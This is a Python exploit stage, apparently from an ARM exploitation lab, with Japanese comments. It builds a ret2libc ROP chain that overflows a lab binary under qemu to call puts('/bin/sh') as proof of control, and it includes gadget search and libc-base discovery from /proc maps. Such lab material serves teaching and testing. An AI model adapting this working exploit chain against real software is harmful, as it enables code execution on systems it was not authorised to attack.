"""NX を回避して libc を呼ぶ（Lv10）。

Lv3 では「スタック上のコードを走らせる」形が NX で止まった。ここではスタックを
実行せず、**libc の中の命令**へ戻す（ret2libc）。

- 題材: `hello_armhf_read`（入力が `read(2)`）。`scanf("%s")` 版だと libc のアドレスに
  空白バイト（0x0a / 0x0c など）が入った環境で入力が切れる —— CI のランナーでは
  libc base が `0x41050000` になり、`puts` の下位バイトが 0x0a になった（実測）。
  `read` なら生バイトをそのまま置ける。フレームが 4 バイトずれるので `OFF_PC_READ` を使う
- ガジェット: libc 内の `pop {r0, r4, pc}`（オフセット `0x723f4`。実行時に libc から探す）
- 呼ぶ関数: `puts` に libc 内の `/bin/sh` のアドレスを渡す → `/bin/sh` が出力される
- 証拠: 出力に `/bin/sh` が出ること。**ペイロードには文字列を入れていない**
  （入っているのはアドレスの4バイトだけ）ので、題材の `printf("%s\n", buf)` の
  echo では出せない = 偽陽性にならない
- libc のベースは `/proc/<pid>/maps` から取る（qemu はゲストを自分に写すので読める。
  実測では固定の `0x40860000` だが、焼き込むと環境が変わったときに黙って壊れる）
- すべてのアドレスは4バイトに空白（0x09-0x0d, 0x20）を含まないことを確認する。
  含む場合は `scanf("%s")` が切れるので段階として FAIL にする

**ARM の落とし穴**: `pop {…, pc}` で関数へ「飛ぶ」と `lr` は直前の値のままなので、
その関数が `pop {…, pc}` で戻るときの戻り先は**ゴミ**になる（x86 のようにスタック上の
次のアドレスへは戻らない）。だから「puts の後に exit(7)」のような多段のチェーンは、
`lr` を設定できるガジェットが要る。libc には `pop {r0, lr, pc}` 系が無いことを
5 通り探して確認済み（`pop {r0,r4,pc}` だけがある）。ここでは1回呼んで出力を証拠にし、
そのあとは落ちるに任せる。
"""
from .common import *

from . import marker as stage_marker

MARKER = stage_marker(10).encode()
# glibc のビルド差に備え、r0 と pc を同時に pop する候補列を順に探索する（T160 / T338）。
# (バイト列, Thumb ビット加算, r0 の後に積むダミーワード数)
POP_R0_CANDIDATES = (
    (bytes.fromhex("1180bde8"), 0, 1),   # ARM:   pop {r0, r4, pc}
    (bytes.fromhex("0180bde8"), 0, 0),   # ARM:   pop {r0, pc}
    (bytes.fromhex("11bd"), 1, 1),       # Thumb: pop {r0, r4, pc}
    (bytes.fromhex("09bd"), 1, 1),       # Thumb: pop {r0, r3, pc}
    (bytes.fromhex("01bd"), 1, 0),       # Thumb: pop {r0, pc}
)


def _locate_pop_r0() -> tuple[int, int] | None:
    """libc 内から `pop {r0, ..., pc}` ガジェットを探し `(offset_with_mode_bit, dummy_words)` を返す。"""
    for pat, thumb_bit, n_dummy in POP_R0_CANDIDATES:
        try:
            off = find_gadget(pat)
        except RuntimeError:
            continue
        align = 2 if thumb_bit else 4
        if off % align == 0:
            return off | thumb_bit, n_dummy
    return None


def run() -> bool:
    libc = libc_elf()
    found = _locate_pop_r0()
    if found is None:
        log.failure("libc 内に pop {r0, ..., pc} ガジェットが見つからない")
        return False
    gadget_off, n_dummy = found
    puts_off = libc.symbols["puts"]

    # /bin/sh の文字列は libc の中にある（ペイロードには入れない）
    with open(LIBC_PATH, "rb") as fp:
        sh_off = fp.read().find(b"/bin/sh\x00")
    if sh_off < 0:
        log.failure("libc に /bin/sh が無い")
        return False

    # read(2) は短い読み取りを返すことがある（payload の後半が次の read に回ると
    # buf の先頭から書き直されて戻り先が壊れる）。外れたらプロセスごとやり直す。
    for attempt in range(3):
        io = spawn("hello_armhf_read")
        base = libc_base(io.pid)
        if base is None:
            log.failure("libc のベースが maps から取れない")
            io.close()
            return False
        gadget, sh, puts = base + gadget_off, base + sh_off, base + puts_off
        if attempt == 0:
            log.info(f"libc base = {base:#x} gadget = {gadget:#x} puts = {puts:#x} /bin/sh = {sh:#x}")
            blocked = [f"{n}={a:#x}" for n, a in
                       (("gadget", gadget), ("puts", puts), ("/bin/sh", sh)) if not clean_addr(a)]
            if blocked:
                log.info("scanf 版なら切れていたアドレス: " + ", ".join(blocked))

        dummies = [p32(0)] * n_dummy
        payload = flat_arch(b"A" * OFF_PC_READ, p32(gadget), p32(sh), *dummies, p32(puts))
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if b"/bin/sh" in out:
            break
        log.info(f"attempt {attempt + 1}: puts が呼ばれていない（rc={rc}）→ やり直す")

    if b"/bin/sh" not in out:
        log.failure(f"puts が呼ばれていない（rc={rc}）: {out[-120:]!r}")
        return False
    log.info(f"puts('/bin/sh') が出力された（rc={rc}。チェーンは lr が無いのでここで終わる）")
    print(MARKER.decode())
    return True
